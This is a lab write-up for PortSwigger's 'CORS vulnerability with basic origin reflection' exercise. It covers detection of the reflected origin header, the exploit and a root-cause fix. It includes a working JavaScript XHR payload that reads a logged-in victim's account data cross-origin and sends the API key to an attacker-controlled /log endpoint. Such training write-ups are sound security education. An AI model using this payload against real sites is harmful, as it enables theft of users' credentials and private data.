# PortSwigger Lab Write-up — CORS Vulnerability with Basic Origin Reflection

Dec 27, 2026

## Table of Contents

1. Lab overview and objective
2. Step 1–2: Logging in and spotting the ACAO header
3. Step 3–4: Confirming arbitrary origin reflection
4. Step 5: Building the exploit
5. Step 6–7: Delivering the exploit and stealing the key
6. Result and root cause

## Lab overview and objective

Lab: **CORS vulnerability with basic origin reflection** (PortSwigger Web Security Academy, Same-origin policy / CORS category).

The target site has a misconfigured CORS setup: its `/accountDetails` API blindly reflects whatever `Origin` header a request sends back into the `Access-Control-Allow-Origin` response header, and also sets `Access-Control-Allow-Credentials: true`. That combination means any website on the internet can read a logged-in victim’s account data cross-origin, including their API key.

**Goal:** log in as `wiener:peter`, find the account page, use CORS misconfiguration to steal the victim’s API key via cross-site AJAX, and submit that key to solve the lab.

## Step 1–2: Logging in and spotting the ACAO header

1. Opened the lab and logged in with the supplied credentials `wiener:peter`.
2. With Burp’s browser intercepting traffic, visited **My account** and let the page load, then checked Burp’s **HTTP history**.
3. Found a `GET /accountDetails` request fired by the page’s own JavaScript. Its response carried:
   - `Access-Control-Allow-Origin: <the request's own Origin>` — reflected verbatim
   - `Access-Control-Allow-Credentials: true`

This reflection is the bug: a correctly configured API should only allow a fixed, trusted origin, not echo back whatever Origin it receives.![Burp HTTP history: GET /accountDetails response reflecting the Origin back in Access-Control-Allow-Origin](images/image-dd2d7deac0a9d26a.png)

![Lab page showing the task and solution overview](images/image-e2d456a92c3aee35.png)

## Step 3–4: Confirming arbitrary origin reflection

1. Sent the `GET /accountDetails` request to **Burp Repeater**.
2. Added a spoofed header: `Origin: https://example.com`, then resent the request.
3. The response’s `Access-Control-Allow-Origin` header reflected `https://example.com` back exactly, confirming the server trusts *any* origin, not just its own. Combined with `Access-Control-Allow-Credentials: true`, this proves a malicious site can make an authenticated, credentialed request and read the JSON response.

![Burp Repeater: spoofed Origin: https://example.com reflected back in Access-Control-Allow-Origin](images/image-4e1e316d18a23979.png)

## Step 5: Building the exploit

In Portswigger’s **Go to exploit server**, crafted the following HTML/JS payload as the response body:

```html
<script>
  var req = new XMLHttpRequest();
  req.onload = reqListener;
  req.open('get','https://0a6800b8036b069c80dafdca00a300f8.web-security-academy.net/accountDetails',true);
  req.withCredentials = true;
  req.send();

  function reqListener() {
    location='/log?key='+this.responseText;
  };
</script>
```

What it does:

- Fires a credentialed (`withCredentials = true`) cross-origin `GET` to the victim’s `/accountDetails` endpoint from the exploit server’s own origin.
- Because the server reflects any origin and allows credentials, the browser lets the script read the response.
- `reqListener` redirects the victim’s browser to the attacker’s own `/log` endpoint with the stolen response (the account JSON, including the API key) appended as a query string — which lands in the exploit server’s access log for the attacker to read.

![Exploit server 'Craft a response' panel with the XHR payload loaded](images/image-64e6efd56cf31d0d.png)

## Step 6–7: Delivering the exploit and stealing the key

1. Clicked **Store**, then **View exploit** to confirm the script runs and hits the real `/accountDetails` endpoint.
2. Clicked **Deliver exploit to victim**, the lab’s simulated victim (`wiener`, logged in as the admin/target user in its own browser) loads the hosted exploit page.
3. The victim’s browser silently makes the credentialed cross-origin request, retrieves their account JSON (including their private `apiKey`), and gets redirected to `/log?key=...` with that data appended.
4. Opened **Access log** on the exploit server and found the victim’s request line, with their API key sitting in the query string in plain text.
5. Copied the leaked key and submitted it via **Submit solution** on the lab page.

![Exploit server access log with the victim's GET /log?key=... request carrying the stolen apiKey, highlighted](images/image-e92d0d1e3ec375c2.png)

## Result and root cause

**Result:** Lab marked **Solved**. The stolen `apiKey` from the victim’s account proved full cross-origin exfiltration of session-bound data.

**Root cause:** the server generated `Access-Control-Allow-Origin` dynamically from the request’s `Origin` header instead of validating it against an allow-list, while also setting `Access-Control-Allow-Credentials: true`. That combination defeats the same-origin policy entirely for credentialed requests.

**Fix:** validate `Origin` against a strict, server-side allow-list of trusted domains before reflecting it, and never combine a wildcard or reflected origin with `Access-Control-Allow-Credentials: true`.

![PortSwigger lab marked Solved](images/image-af1f1757c16c894b.png)
